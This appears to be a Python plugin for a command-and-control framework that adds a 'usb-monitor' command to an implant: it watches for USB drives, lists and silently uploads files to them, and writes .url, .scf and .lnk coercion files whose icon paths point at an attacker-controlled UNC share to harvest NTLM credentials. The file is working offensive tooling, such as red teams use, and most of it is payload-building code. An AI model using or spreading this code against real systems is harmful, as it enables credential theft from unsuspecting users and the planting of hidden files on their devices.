import conquest
import os.path
import re
import struct

ASYNC_DLL = conquest.resources_root() + "/async-bof-loader/dist/async-bof.dll"
EXPORT_FUNC = "Run"
SCRIPT_DIR = os.path.dirname(__file__)

if not os.path.exists(ASYNC_DLL):
    raise FileNotFoundError(f"Async BOF DLL not found: {ASYNC_DLL}")

# Action type bitmask (list & put can be used simultaneously)
ACTION_NONE = 0         # 0x00
ACTION_LIST = 1 << 0    # 0x01 
ACTION_PUT = 1 << 1     # 0x02

UNC_PATTERN = re.compile(r"^\\\\[^\\]+\\[^\\]+$")

def create_url(unc_target):
    return (
        "[InternetShortcut]\r\n"
        "URL=https://onedrive.com\r\n"
        f"IconFile={unc_target}\\icon.ico\r\n"
        "IconIndex=0\r\n"
    ).encode('utf-8')

def create_scf(unc_target):
    return (
        "[Shell]\r\n"
        "Command=2\r\n"
        f"IconFile={unc_target}\\icon.ico\r\n"
        "[Taskbar]\r\n"
        "Command=ToggleDesktop\r\n"
    ).encode('utf-8')

# https://winprotocoldoc.z19.web.core.windows.net/MS-SHLLINK/%5bMS-SHLLINK%5d-250610.pdf
def create_lnk(unc_target):
    LINK_CLSID = bytes([0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46])
    header = struct.pack(
        '<I16sIIQQQIIIHHII',
        0x4C, LINK_CLSID,
        0x000000C0,     # LinkFlags: HasIconLocation | IsUnicode
        0,              # FileAttributes
        0, 0, 0,        # CreationTime, AccessTime, WriteTime
        0,              # FileSize
        0,              # IconIndex
        0x00000001,     # ShowCommand: SW_SHOWNORMAL
        0, 0, 0, 0,     # HotKey, Reserved1, Reserved2, Reserved3
    )
    icon_location = struct.pack('<H', len(unc_target)) + unc_target.encode('utf-16-le')
    return header + icon_location

COERCERS = {
#  "extension": [creation function, default file name]
    "url": [create_url, "OneDrive.url"], 
    "scf": [create_scf, "Desktop.scf"], 
    "lnk": [create_lnk, "Desktop.lnk"]
}

def _usbMonitor(agentId, cmdline, args):
    list_files = conquest.get_bool(args, 0)
    put_file_path = conquest.get_string(args, 1)
    extension = conquest.get_string(args, 2)
    target = conquest.get_string(args, 3)
    name = conquest.get_string(args, 4)
    hidden = conquest.get_bool(args, 5)

    action = ACTION_NONE
    file_contents = b""
    file_name = ""

    # Directory listing
    if list_files:
        action |= ACTION_LIST

    # File upload
    if put_file_path:
        try:
            with open(put_file_path, 'rb') as f:
                file_contents = f.read()
        except Exception as e:
            conquest.error(agentId, f"Failed to read file: {e}", cmdline)
            return
        action |= ACTION_PUT
        file_name = name if name else os.path.basename(put_file_path)

    # Coercion
    elif extension:
        if extension not in COERCERS:
            conquest.error(agentId, f"Invalid type '{extension}'. Expected one of the following: url, scf, lnk", cmdline)
            return
        if not target:
            conquest.error(agentId, "Missing required flag: --target", cmdline)
            return
        if not UNC_PATTERN.match(target):
            conquest.error(agentId, f"Invalid target: expected \\\\<host>\\<share>, got: {target}", cmdline)
            return

        action |= ACTION_PUT
        file_contents = COERCERS[extension][0](target)
        file_name = name if name else COERCERS[extension][1]
        
    bof = os.path.join(SCRIPT_DIR, "usb-monitor.x64.o")
    params = conquest.bof_pack("izbi", [
        action,
        file_name,
        file_contents,
        int(hidden),
    ])

    if os.path.exists(bof):
        conquest.execute_alias(agentId, cmdline, f"dll {ASYNC_DLL} {EXPORT_FUNC} {conquest.async_bof_pack(bof, params)}")
    else:
        conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)

cmd_usbMonitor = (
    conquest.createCommand(name="usb-monitor", description="Notify when a USB device is connected/disconnected (async).", example="usb-monitor",
                           message="Tasked agent to notify when a USB device is connected or disconnected.", mitre=["T1120"])
            .addFlagBool("--list", "list-files", "List files and directories on the connected USB drive.")
            .addFlagString("--put", "file", "Path to the file to upload to the connected USB drive.")
            .addFlagString("--coerce", "type", """Upload a coercion file to force NTLM authentication to an attacker-controlled system. Requires --target.
Available options:
  - url
  - scf
  - lnk""")
            .addFlagString("--target", "target", "UNC path to attacker-controlled system for coercion. Expected format: \\\\<hostname>\\<share>.")
            .addFlagString("--name", "name", "Name of the uploaded file.")
            .addFlagBool("--hidden", "hidden", "Hide the uploaded file on the USB drive.")
            .setHandler(_usbMonitor)
).registerToGroup("situational awareness")

